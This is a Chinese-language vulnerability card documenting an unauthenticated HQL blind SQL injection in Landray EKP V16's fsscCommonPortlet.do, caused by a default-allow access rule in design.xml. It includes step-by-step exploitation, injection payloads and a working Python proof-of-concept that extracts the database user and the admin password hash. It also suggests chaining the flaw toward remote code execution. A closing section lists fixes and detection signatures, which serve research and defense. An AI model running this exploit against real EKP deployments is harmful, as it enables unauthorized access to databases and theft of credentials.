---
id: web-java-component-landray-ekp-fssc-common-portlet-hql-sqli-unauth
title: 蓝凌 EKP V16 /fssc/common/ 模块 defaultValidator=true 默认放行：未列入 design.xml 校验路径的 fsscCommonPortlet.do 匿名可达，fdNum 拼接 Hibernate createQuery 形成布尔盲注
type: scenario
domain: web
path: web/java/component
technique: landray-ekp-design-xml-default-validator-unauth-hql-sqli
tags:
- web
- java
- landray
- ekp
- sqli
- hql
- hibernate
- auth
- unauthorized
- design-xml
cve: []
severity: high
confidence: high
status: verified
affected_versions: V16（原文标题明确；本地测试环境 V16.0.6.R.20220729）
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1131
  verified_at: '2026-12-13T07:48:40+08:00'
  notes: 已对照原文全文与2张图片核对：原文代码getICareByFdId用StringBuilder拼接fdNum进Hibernate createQuery、design.xml module defaultValidator=true且仅tree.jsp*/transfer_field/transfer_log挂roleValidator、fsscCommonPortlet.do未登记故匿名可达，均与卡片一致；img01 saveICare返回result哈希190babbd24bb484270f9b0d4a2ea1b58、img02 fdNum=asdasd' or '1'='1 回显docSubject等字段，盲注oracle与原文POC脚本一致；affected_versions V16依据原文标题明确，测试环境V16.0.6.R.20220729已注明；标题/别名/正文无比赛名；dedup近邻均为同产品其他漏洞(related)非重复
url: /docs/web/java/component/web-java-component-landray-ekp-fssc-common-portlet-hql-sqli-unauth/
draft: false
kb_aliases:
- 蓝凌 EKP SQL 注入
- Landray EKP fsscCommonPortlet
- getICareByFdId 注入
- design.xml defaultValidator=true
- 模块默认放行未授权
- Hibernate createQuery 拼接注入
- fdNum 布尔盲注
---

## 一句话结论

蓝凌 EKP 的 `design.xml` 按 `/fssc/common/` 模块配置访问控制时使用 `defaultValidator="true"`（模块内默认校验恒真、相当于免鉴权），只为 `tree.jsp*`、`fssc_common_transfer_field/*`、`fssc_common_transfer_log/*` 三个子路径显式挂上 `roleValidator`；不在这些路径中的 `fssc/common/fssc_common_portlet/fsscCommonPortlet.do` 因此可匿名访问，其 `getICareByFdId` 方法把请求参数 `fdNum` 直接拼进 Hibernate HQL（`createQuery`），形成未授权的布尔盲注，可逐字符提取数据库用户、用户口令哈希等数据；同 Action 的 `saveICare` 还可先写入可控记录，为回显构造数据。

## 原理

- **路由**：`.do` 请求按 Spring MVC/框架映射到 `FsscCommonPortletAction`（包 `com.landray.kmss.fssc.common`），`method` 参数分发到 `getICareByFdId`。方法只允许 POST，其余无鉴权。
- **注入 sink**：方法内部用 `StringBuilder` 拼接 HQL：
  `select ... from <FsscCommonICare 实体名> where 1 = 1 and IsFollow = '1' and docCreator = '<当前用户 fdId>'`，随后 `if (StringUtil.isNotNull(fdNum)) sql.append(" and fdNum ='" + fdNum + "'")`，最后 `getHibernateSession().createQuery(sql.toString()).list()`。`fdNum` 完全来自请求，字符串拼接进入 HQL 语法层；`' or '1'='1` 等字面量即可改变条件。Hibernate 会把未识别的函数按方言透传给底层数据库，原文在 MSSQL 上用 `user_name()`、`substring`、`ascii` 组成布尔条件完成盲注。
- **未授权根因**：`WEB-INF/KmssConfig/fssc/common/design.xml` 中 `<module urlPrefix="/fssc/common/" defaultValidator="true">` 的 `true` 是"默认校验通过"；只有 `<request path="...">` 显式列出的路径才套用 `roleValidator(role=...)`。新增的 `fssc_common_portlet/fsscCommonPortlet.do` 没有被列入，因此命中默认放行——"默认 allow + 逐路径 deny"的白名单式权限配置本身把新模块暴露为匿名。
- **盲注 oracle**：条件为真时查询返回记录，HTTP 响应 JSON 含 `docSubject`、`fdName` 等字段；为假时无记录/字段缺失。由此可对任意表达式做真假判定。实体名与字段名可从 jar/design 配置或 HQL 报错获得，原文直接使用 `com.landray.kmss.sys.organization.model.SysOrgPerson` 实体与 `fdLoginName`/`fdPassword` 字段。
- **为什么要先 save**：`getICareByFdId` 按 `docCreator = 当前用户 fdId` 过滤 `IsFollow='1'` 的记录；未登录会话的 `UserUtil.getUser().getFdId()` 可能为空，表内无数据时盲注 oracle 无回显。`saveICare`（同一 Action）可匿名写入一条 `fdNum/docSubject/fdName/IsFollow` 可控的记录，使注入查询有基础行可返回，从而稳定构造响应差异。
- **影响**：未授权读取数据库（数据库版本/当前用户/业务数据），并可提取管理员账号哈希离线破解；结合 EKP 其他未授权面可进一步到后台 RCE。
- **版本**：原文标题针对 V16，本地测试环境为 V16.0.6.R.20220729；其他版本需确认 design.xml 与 Action 是否一致。

## 触发条件

- 目标为蓝凌 EKP V16（或 design.xml 同样把 `/fssc/common/` 模块设为 `defaultValidator="true"` 的版本）。
- `/fssc/common/fssc_common_portlet/fsscCommonPortlet.do` 未出现在任何 `<request path>` 的校验配置中，匿名可达。
- Action 的 `getICareByFdId`/`saveICare` 可通过 `method` 参数调用，`fdNum` 被拼接进入 `createQuery`。
- 数据库方言支持 payload 所需函数（原文 MSSQL：`user_name()`/`substring`/`ascii`；MySQL/Oracle 需换成对应函数）。
- 盲注 oracle 依赖查询能返回至少一行：先调用 `saveICare` 写入可控记录（`IsFollow='1'`、当前用户条件匹配）。

## 利用步骤

1. **探测可达**：`POST /ekp/fssc/common/fssc_common_portlet/fsscCommonPortlet.do`，`method=saveICare&fdId=&fdNum=1&docSubject=1&fdName=1&createTime=1&fdStatus=1`，返回 JSON `{"result":"<32位hash>"}` 说明未授权可达并已落一条记录。
2. **真假判定**：`method=getICareByFdId&fdNum=asdasd' or '1'='2&ordertype=down` 无 `docSubject`；改为 `'1'='1` 时响应含 `docSubject/fdName/createTime/fdStatus/IsFollow` 字段。
3. **布尔盲注**：对 `ascii(substring((user_name()),i,1)) < mid` 做二分，恢复数据库当前用户（原文脚本用响应是否含 `docSubject` 作为真值）。
4. **取口令**：对 `ascii(substring((select fdPassword from com.landray.kmss.sys.organization.model.SysOrgPerson where fdLoginName='<user>'),i,1))` 二分，逐字符恢复 32 位 md5 口令哈希，离线破解。
5. **横向**：按实体/字段清单继续取管理员账号、会话/配置等表；若需回显优先确认 `/fssc/common/` 下其他未校验 Action。

## PoC

```python
import requests
URL = "http://<target>/ekp/fssc/common/fssc_common_portlet/fsscCommonPortlet.do"
HEAD = {"User-Agent": "Mozilla/5.0"}

# 1) 先写一条可控记录，保证注入查询有返回行
requests.post(URL, data={"method": "saveICare", "fdId": "", "fdNum": "1",
                         "docSubject": "1", "fdName": "test", "createTime": "1",
                         "fdStatus": "1"}, headers=HEAD)

def oracle(expr):
    data = {"method": "getICareByFdId", "ordertype": "down",
            "fdNum": "aNsSl' or ({}) and '1'='1".format(expr)}
    return "docSubject" in requests.post(URL, data=data, headers=HEAD).text

def extract(expr, maxlen=64):
    out = ""
    for i in range(1, maxlen + 1):
        low, top = 1, 255
        while low < top:                       # 二分 ascii(substring((expr),i,1)) < mid
            mid = (low + top) // 2
            if oracle("ascii(substring(({}),{},1)) < {}".format(expr, i, mid)):
                top = mid
            else:
                low = mid + 1
        if low <= 1 or low >= 254:
            break
        out += chr(low - 1)
    return out

print("db_user :", extract("user_name()"))
print("password:", extract("select fdPassword from com.landray.kmss.sys.organization.model.SysOrgPerson where fdLoginName='admin'", 32))
```

说明：payload 与函数名按 MSSQL 方言；MySQL/Oracle 需替换 `user_name()`/`substring`/`ascii` 并调整实体/表名。原文脚本在本地环境 V16.0.6.R.20220729 实测布尔差异（截图 01/02），卡片未复跑。

## 变体与关联

- **同产品其他未授权面**：`[[web-java-component-landray-ekp-sysuicomponent-replaceextend-directory-copy]]` 是"新模块忘记在 design.xml 挂校验"导致未授权目录复制 → 前台 RCE；本卡是同一配置模式下未登记 Action 的未授权 HQL 注入，两者可对照审计 `WEB-INF/KmssConfig/**/design.xml`。
- **同 sink 手法**：`[[web-generic-sqli-hibernate-hql-native-query-injection]]`（createQuery/createNativeQuery 拼接与命名查询 replace 陷阱）；HQL 的 UNION/注释限制与方言函数透传可参考该卡。
- **变体**：`defaultValidator` 若换成 `roleValidator(role=ROLE_...)` 但角色可自注册/默认分配，还可注册普通账号后访问；`fdNum` 若进 `createNativeQuery` 则可直接 UNION/堆叠；盲注 oracle 也可换成时间盲注（MSSQL `waitfor delay`）或报错（`convert(int, ...)`）。
- **关联**：`[[web-java-component-landray-ekp-dataxml-sbean-beanshell-rce]]`、`[[web-java-component-landray-ekp-varkind-custom-file-read-admin-password-ssrf-jndi-rce]]` 与 `[[web-java-component-landray-ekp-redirectservlet-uiext-unauth-file-read]]` 均为 EKP 未授权入口，可按版本组合成"未授权取数→后台→RCE"链。

## 检测与防御

- **代码层**：HQL 使用命名参数/`setParameter`，不做 `StringBuilder` 拼接；对 `fdNum` 做格式白名单（如仅允许数字/固定前缀）。
- **权限配置**：`design.xml` 不要使用 `defaultValidator="true"` 的默认放行；对每个新增 `/fssc/common/**` Action 显式声明 `roleValidator`，并在框架层把"未配置路径"默认拒绝（deny by default）。上线前用 URL 清单与 design.xml 做差集审计。
- **升级与网关**：升级修复版本；WAF 拦截 `fdNum` 中的引号/布尔/函数特征；网关对 `/fssc/common/` 未授权路径做鉴权兜底。
- **检测信号**：匿名请求 `fsscCommonPortlet.do?method=getICareByFdId` 且 `fdNum` 含 `'`、`or`、`ascii(`, `substring(`, `user_name()`；同一来源先 `saveICare` 再密集调用 `getICareByFdId`（盲注二分请求量特征）；响应中出现异常长度的 `docSubject`/字段值。
